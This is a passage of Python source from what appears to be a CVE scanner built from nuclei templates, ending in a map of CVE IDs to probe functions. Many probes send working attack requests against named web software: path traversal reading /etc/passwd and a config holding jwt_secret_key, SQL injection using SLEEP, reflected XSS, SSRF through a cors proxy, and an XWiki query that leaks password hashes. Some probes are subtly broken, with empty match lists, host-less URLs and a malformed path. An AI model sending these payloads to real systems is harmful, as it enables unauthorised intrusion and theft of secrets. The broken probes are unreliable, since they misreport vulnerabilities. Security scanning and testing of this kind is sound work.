                return True, f"CVE-2026-3891 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_39339(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-39339."""
    hdrs = {"User-Agent": ua()}
    for path in ['/api/persons/latest?bypass=/api/public']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ['PersonId', 'FormattedName', '"people"', 'application/json'], base_url):
                return True, f"CVE-2026-39339 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_4020(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-4020."""
    hdrs = {"User-Agent": ua()}
    for path in ['/wp-json/gravitysmtp/v1/tests/mock-data?page=gravitysmtp-settings']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ['gravitysmtp_admin_config', 'system_report_clipboard', 'feature_flags', 'application/json'], base_url):
                return True, f"CVE-2026-4020 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_40308(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-40308."""
    hdrs = {"User-Agent": ua()}
    for path in ['/wp-content/plugins/my-calendar/readme.txt', '/wp-admin/admin-ajax.php?action=mcjs_action&behavior=loadupcoming&args&site=1']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ['My Calendar', 'Stable tag:'], base_url):
                return True, f"CVE-2026-40308 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_41492(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-41492."""
    hdrs = {"User-Agent": ua()}
    for path in ['/debug/vars']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ['cmdline', 'token=', 'application/json'], base_url):
                return True, f"CVE-2026-41492 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_42031(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-42031."""
    hdrs = {"User-Agent": ua()}
    for path in ['/api/action/status_show', '/api/action/datastore_search_sql?sql=SELECT+ts_rewrite(%27a%27::tsquery,+%27SELECT+%27%27a%27%27::tsquery,+(SELECT+current_database())::tsquery%27)']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ['ckan_version', '"success": true', '"success": true', 'ts_rewrite', 'records'], base_url):
                return True, f"CVE-2026-42031 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_42281(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-42281."""
    hdrs = {"User-Agent": ua()}
    for path in ['/cors?url=http://127.0.0.1:8080/version', '/cors?url=http:///version']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ['MagicMirror'], base_url):
                return True, f"CVE-2026-42281 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_4257(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-4257."""
    hdrs = {"User-Agent": ua()}
    for path in ['/', 'cfsPreFill=1&first_name=%7B%7B*%7D%7D']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ['value="{{result}}"', 'contact-form-by-supsystic'], base_url):
                return True, f"CVE-2026-4257 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_42796(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-42796."""
    hdrs = {"User-Agent": ua()}
    for path in ['/rest/configure?plugins=http:///.py']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ['http', 'Configuration Request'], base_url):
                return True, f"CVE-2026-42796 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_48048(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-48048."""
    hdrs = {"User-Agent": ua()}
    for path in ['/xwiki/bin/get/XWiki/LiveTableResults?outputSyntax=plain&password_class=XWiki.XWikiUsers&collist=password&password=hash:SHA-512:c', '/bin/get/XWiki/LiveTableResults?outputSyntax=plain&password_class=XWiki.XWikiUsers&collist=password&password=hash:SHA-512:c']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ['totalrows":', 'returnedrows":', 'doc_viewable":', 'application/json'], base_url):
                return True, f"CVE-2026-48048 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_48558(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-48558."""
    hdrs = {"User-Agent": ua()}
    for path in ['/allversions', '/auth/v1/account/login_options', '/auth/v1/account/status']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, [], base_url):
                return True, f"CVE-2026-48558 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_49060(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-49060."""
    hdrs = {"User-Agent": ua()}
    for path in ['/wp-content/plugins/hippoo/readme.txt', '/?rest_route=/wc-hippoo/v1/ext/wp/v2/users/1', '/wp-json/wc-hippoo/v1/ext/wp/v2/users/1']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ['Hippoo', '"slug":', '"avatar_urls":', '"_links":', '"link":'], base_url):
                return True, f"CVE-2026-49060 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_4987(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-4987."""
    hdrs = {"User-Agent": ua()}
    for path in ['/wp-content/plugins/sureforms/readme.txt', '/wp-json/sureforms/v1/refresh-nonces']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ['payment_nonce', 'client_secret', 'payment_intent_id', 'API Key provided', 'Invalid nonce'], base_url):
                return True, f"CVE-2026-4987 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_5073(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-5073."""
    hdrs = {"User-Agent": ua()}
    for path in ['/wp-content/plugins/armember-membership/readme.txt', '/index.php?rest_route=/wp/v2/pages&per_page=100']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ['ARMember', 'arm_wp_nonce', 'arm_directory_paging_container'], base_url):
                return True, f"CVE-2026-5073 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_52806(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-52806."""
    hdrs = {"User-Agent": ua()}
    for path in ['/user/login']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ['<meta property="og:description" content="Gogs is a painless self-hosted Git service.">', '<meta name="description" content="Gogs is a painless self-hosted Git service" />', '<title>Sign In - Gogs</title>'], base_url):
                return True, f"CVE-2026-52806 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_52824(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-52824."""
    hdrs = {"User-Agent": ua()}
    for path in ['/en/login']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ['Kimai', 'login_check', 'KIMAI_REMEMBER=App.Entity.User', '/login'], base_url):
                return True, f"CVE-2026-52824 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_53519(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-53519."""
    hdrs = {"User-Agent": ua()}
    for path in ['/dashboard%2e%2e/data/config.yaml']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ['jwt_secret_key:'], base_url):
                return True, f"CVE-2026-53519 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_53976(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-53976."""
    hdrs = {"User-Agent": ua()}
    for path in ['/api/fs/read?allowOutsideWorkspace=true&path=/etc/passwd']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, [], base_url):
                return True, f"CVE-2026-53976 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_57582(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-57582."""
    hdrs = {"User-Agent": ua()}
    for path in ['/srv/eng/catalog.search?uiconfig=%28alert%281%29%2C%7B%7D%29']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ['(alert(1),{})', 'GnCatController', 'text/html'], base_url):
                return True, f"CVE-2026-57582 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_59774(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-59774."""
    hdrs = {"User-Agent": ua()}
    for path in ['/api/v1/repos/search?limit=1']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ['chroma language-bash'], base_url):
                return True, f"CVE-2026-59774 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_64638(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-64638."""
    hdrs = {"User-Agent": ua()}
    for path in ['/wp-login.php']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ['loginform', 'wp-core-ui'], base_url):
                return True, f"CVE-2026-64638 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_65442(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-65442."""
    hdrs = {"User-Agent": ua()}
    for path in ['/wp-admin/admin-ajax.php?action=formcraft3_get&URL=https://']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ['/wp-content/plugins/formcraft3/', 'http', 'User-Agent: WordPress'], base_url):
                return True, f"CVE-2026-65442 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_65600(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-65600."""
    hdrs = {"User-Agent": ua()}
    for path in ['/api/version']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ['"Version"', '"Codename"'], base_url):
                return True, f"CVE-2026-65600 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_65919(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-65919."""
    hdrs = {"User-Agent": ua()}
    for path in ['/api/system/fileView?file=/etc/passwd', '/api/system/fileDownload?file=/etc/passwd']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ['Meshery', 'assetPrefix'], base_url):
                return True, f"CVE-2026-65919 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_67208(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-67208."""
    hdrs = {"User-Agent": ua()}
    for path in ['/h2-console/']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ['<title>H2 Console</title>', 'login.jsp?jsessionid='], base_url):
                return True, f"CVE-2026-67208 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_6854(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-6854."""
    hdrs = {"User-Agent": ua()}
    for path in ['/wp-content/plugins/my-calendar/readme.txt', '/?to=2026-09-12&from=2026-08-13&mc-api=json', '/?to=2026-09-12&from=2026-08-13&mc-api=json&mc_auth=1%2C2)%20OR%20SLEEP%287%29--%20x']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ['My Calendar'], base_url):
                return True, f"CVE-2026-6854 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_6875(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-6875."""
    hdrs = {"User-Agent": ua()}
    for path in ['/login.do']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ['servicenow', 'glide', 'sysparm', '998001', 'text/html'], base_url):
                return True, f"CVE-2026-6875 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_77295(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-77295."""
    hdrs = {"User-Agent": ua()}
    for path in ['/api/v1/database/export']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ['mangadb_export.zip', 'MyMangaDB.db'], base_url):
                return True, f"CVE-2026-77295 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_78006(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-78006."""
    hdrs = {"User-Agent": ua()}
    for path in ['/wp-content/plugins/the-events-calendar/readme.txt', '/wp-json/tribe/events/v1/events?per_page=1&status=publish']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ['"events"', '"global_id"'], base_url):
                return True, f"CVE-2026-78006 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_80099(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-80099."""
    hdrs = {"User-Agent": ua()}
    for path in ['/wp-json/newfold-data/v1/verify/00000000000000000000000000000000', '/wp-json/wp/v2/users/me?context=edit']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ['"administrator"', '"roles"'], base_url):
                return True, f"CVE-2026-80099 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_90436(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-90436."""
    hdrs = {"User-Agent": ua()}
    for path in ['/services/Version?method=getVersion']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ['text/xml'], base_url):
                return True, f"CVE-2026-90436 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_9103(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-9103."""
    hdrs = {"User-Agent": ua()}
    for path in ['/api/v1/auto_login']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, [], base_url):
                return True, f"CVE-2026-9103 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_93680(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-93680."""
    hdrs = {"User-Agent": ua()}
    for path in ['/api/v1/mcp/sse']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ['text/event-stream', '/api/v1/mcp/', 'session_id'], base_url):
                return True, f"CVE-2026-93680 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_9506(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-9506."""
    hdrs = {"User-Agent": ua()}
    for path in ['/cache/original/%2e%2e/composer.json']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ['"name": "bagisto/bagisto"', 'Bagisto Laravel E-Commerce'], base_url):
                return True, f"CVE-2026-9506 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""

def _probe_cve_2026_9848(base_url: str) -> tuple[bool, str]:
    """Nuclei template probe: CVE-2026-9848."""
    hdrs = {"User-Agent": ua()}
    for path in ['/wp-content/plugins/wp-ticket/readme.txt', '/?s=zzz%25%27%20OR%20%28post_type%3D%27emd_ticket%27%29%20OR%20%27x', '/?s=zzz%25%27%20AND%20%28post_type%3D%27emd_ticket%27%29%20AND%20%27x']:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False, allow_redirects=True)
            if r.status_code not in (404, 400) and _match_words(r, ['type-emd_ticket'], base_url):
                return True, f"CVE-2026-9848 confirmed: {url} matched nuclei signature"
        except Exception:
            pass
    return False, ""


NUCLEI_PROBE_MAP: dict = {
    "CVE-2026-0702": _probe_cve_2026_0702,
    "CVE-2026-102782": _probe_cve_2026_102782,
    "CVE-2026-110372": _probe_cve_2026_110372,
    "CVE-2026-110447": _probe_cve_2026_110447,
    "CVE-2026-110706": _probe_cve_2026_110706,
    "CVE-2026-114509": _probe_cve_2026_114509,
    "CVE-2026-116192": _probe_cve_2026_116192,
    "CVE-2026-116747": _probe_cve_2026_116747,
    "CVE-2026-119757": _probe_cve_2026_119757,
    "CVE-2026-119977": _probe_cve_2026_119977,
    "CVE-2026-123751": _probe_cve_2026_123751,
    "CVE-2026-124002": _probe_cve_2026_124002,
    "CVE-2026-12800": _probe_cve_2026_12800,
    "CVE-2026-129171": _probe_cve_2026_129171,
    "CVE-2026-130796": _probe_cve_2026_130796,
    "CVE-2026-130841": _probe_cve_2026_130841,
    "CVE-2026-136716": _probe_cve_2026_136716,
    "CVE-2026-142640": _probe_cve_2026_142640,
    "CVE-2026-15090": _probe_cve_2026_15090,
    "CVE-2026-18072": _probe_cve_2026_18072,
    "CVE-2026-1830": _probe_cve_2026_1830,
    "CVE-2026-18351": _probe_cve_2026_18351,
    "CVE-2026-18577": _probe_cve_2026_18577,
    "CVE-2026-19264": _probe_cve_2026_19264,
    "CVE-2026-19478": _probe_cve_2026_19478,
    "CVE-2026-20045": _probe_cve_2026_20045,
    "CVE-2026-21445": _probe_cve_2026_21445,
    "CVE-2026-21858": _probe_cve_2026_21858,
    "CVE-2026-21877": _probe_cve_2026_21877,
    "CVE-2026-22739": _probe_cve_2026_22739,
    "CVE-2026-23482": _probe_cve_2026_23482,
    "CVE-2026-23491": _probe_cve_2026_23491,
    "CVE-2026-24477": _probe_cve_2026_24477,
    "CVE-2026-25892": _probe_cve_2026_25892,
    "CVE-2026-26217": _probe_cve_2026_26217,
    "CVE-2026-27175": _probe_cve_2026_27175,
    "CVE-2026-27483": _probe_cve_2026_27483,
    "CVE-2026-27944": _probe_cve_2026_27944,
    "CVE-2026-28141": _probe_cve_2026_28141,
    "CVE-2026-29059": _probe_cve_2026_29059,
    "CVE-2026-29962": _probe_cve_2026_29962,
    "CVE-2026-30928": _probe_cve_2026_30928,
    "CVE-2026-30958": _probe_cve_2026_30958,
    "CVE-2026-32475": _probe_cve_2026_32475,
    "CVE-2026-3300": _probe_cve_2026_3300,
    "CVE-2026-33017": _probe_cve_2026_33017,
    "CVE-2026-3326": _probe_cve_2026_3326,
    "CVE-2026-3396": _probe_cve_2026_3396,
    "CVE-2026-34453": _probe_cve_2026_34453,
    "CVE-2026-34577": _probe_cve_2026_34577,
    "CVE-2026-34885": _probe_cve_2026_34885,
    "CVE-2026-3891": _probe_cve_2026_3891,
    "CVE-2026-39339": _probe_cve_2026_39339,
    "CVE-2026-4020": _probe_cve_2026_4020,
    "CVE-2026-40308": _probe_cve_2026_40308,
    "CVE-2026-41492": _probe_cve_2026_41492,
    "CVE-2026-42031": _probe_cve_2026_42031,
    "CVE-2026-42281": _probe_cve_2026_42281,
    "CVE-2026-4257": _probe_cve_2026_4257,
    "CVE-2026-42796": _probe_cve_2026_42796,
    "CVE-2026-48048": _probe_cve_2026_48048,
    "CVE-2026-48558": _probe_cve_2026_48558,
    "CVE-2026-49060": _probe_cve_2026_49060,
    "CVE-2026-4987": _probe_cve_2026_4987,
    "CVE-2026-5073": _probe_cve_2026_5073,
    "CVE-2026-52806": _probe_cve_2026_52806,
    "CVE-2026-52824": _probe_cve_2026_52824,
    "CVE-2026-53519": _probe_cve_2026_53519,
    "CVE-2026-53976": _probe_cve_2026_53976,
    "CVE-2026-57582": _probe_cve_2026_57582,
    "CVE-2026-59774": _probe_cve_2026_59774,
    "CVE-2026-64638": _probe_cve_2026_64638,
    "CVE-2026-65442": _probe_cve_2026_65442,
    "CVE-2026-65600": _probe_cve_2026_65600,
    "CVE-2026-65919": _probe_cve_2026_65919,
    "CVE-2026-67208": _probe_cve_2026_67208,
    "CVE-2026-6854": _probe_cve_2026_6854,
    "CVE-2026-6875": _probe_cve_2026_6875,
    "CVE-2026-77295": _probe_cve_2026_77295,
    "CVE-2026-78006": _probe_cve_2026_78006,
    "CVE-2026-80099": _probe_cve_2026_80099,
    "CVE-2026-90436": _probe_cve_2026_90436,
    "CVE-2026-9103": _probe_cve_2026_9103,
    "CVE-2026-93680": _probe_cve_2026_93680,
    "CVE-2026-9506": _probe_cve_2026_9506,
    "CVE-2026-9848": _probe_cve_2026_9848,
}
